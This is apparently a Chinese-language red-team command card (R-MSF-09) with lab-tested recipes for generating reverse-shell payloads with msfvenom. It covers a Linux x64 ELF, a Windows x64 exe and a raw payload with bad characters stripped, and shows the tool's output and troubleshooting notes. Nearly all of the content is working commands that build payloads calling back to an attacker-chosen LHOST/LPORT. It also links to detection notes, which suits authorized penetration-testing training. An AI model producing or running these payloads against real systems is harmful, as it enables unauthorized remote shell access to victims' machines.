# msfvenom 基础生成（R-MSF-09）

- 适用系统与版本：Linux；实测 msfvenom（Metasploit Framework 6.5.7-dev，Kali Rolling 2026.3）。
- 前提：知道目标平台、架构、回连地址与端口。
- 占位符：`<LHOST>`、`<LPORT>`、`<OUTFILE>`。
- 证据状态：靶场实测（`work/redteam/lab-20261224/raw/run3.txt` 第 49–60、128 行；`run14.txt` 第 32–56 行）。

## 生成 Linux ELF 反弹 shell

```bash
# -p 载荷路径；LHOST/LPORT 为目标回连的地址端口；-f 输出格式；-o 输出文件
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o <OUTFILE>
```

实测输出：

```text
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 74 bytes
Final size of elf file: 194 bytes
Saved as: rev.elf
```

```text
rev.elf: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, no section header
-rwxrwxrwx 1 WangWei-CM WangWei-CM 194 Dec 21 12:06 rev.elf
```

判读：`No arch selected, selecting arch: x64 from the payload` 是提示不是错误——平台/架构能从载荷名推断时无需显式 `-a`；产物只有 194 字节且 `no section header`，是拼接的裸 ELF 桩，`file` 能识别但本地检查工具会显示无保护。

## 生成 Windows exe

```bash
# Windows x64 反连到 handler
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o rev.exe
```

实测输出：

```text
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: rev.exe
rev.exe: PE32+ executable for MS Windows 4.00 (GUI), x86-64, 5 sections
```

## 指定 badchars 与输出校验

```bash
# -b 指定必须避免的字节，msfvenom 会自动选编码器
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -b '\x00' -o payload.raw
# 生成后用 file/xxd/checksec 核对格式与结构
file <OUTFILE>
xxd <OUTFILE> | head
```

判读：`-f raw` 只输出机器码，不含文件头；可直接嵌入或作为载荷分析。坏字符是否真的清除要用脚本扫描，见 [msfvenom编码.md](msfvenom编码.md)。

## 失败输出与下一分支

- `Error: invalid payload: linux/x64/no_such`：载荷路径不存在，`msfvenom -l payloads` 查全名。
- 生成体积异常小（几十字节）：确认 `-f` 与载荷是否匹配；raw 载荷本来就很小。

## 对应检测观测

- 生成过程是本机操作；产物落盘和其后的执行观测见 [载荷检查.md](载荷检查.md) 与 [检测观测.md](../Shellcode命令卡/检测观测.md)。

## 来源与许可

- 命令与输出为 msfvenom（MSF 6.5.7-dev）实测；选项来自 `msfvenom -h`（`run14.txt`）；许可 BSD。
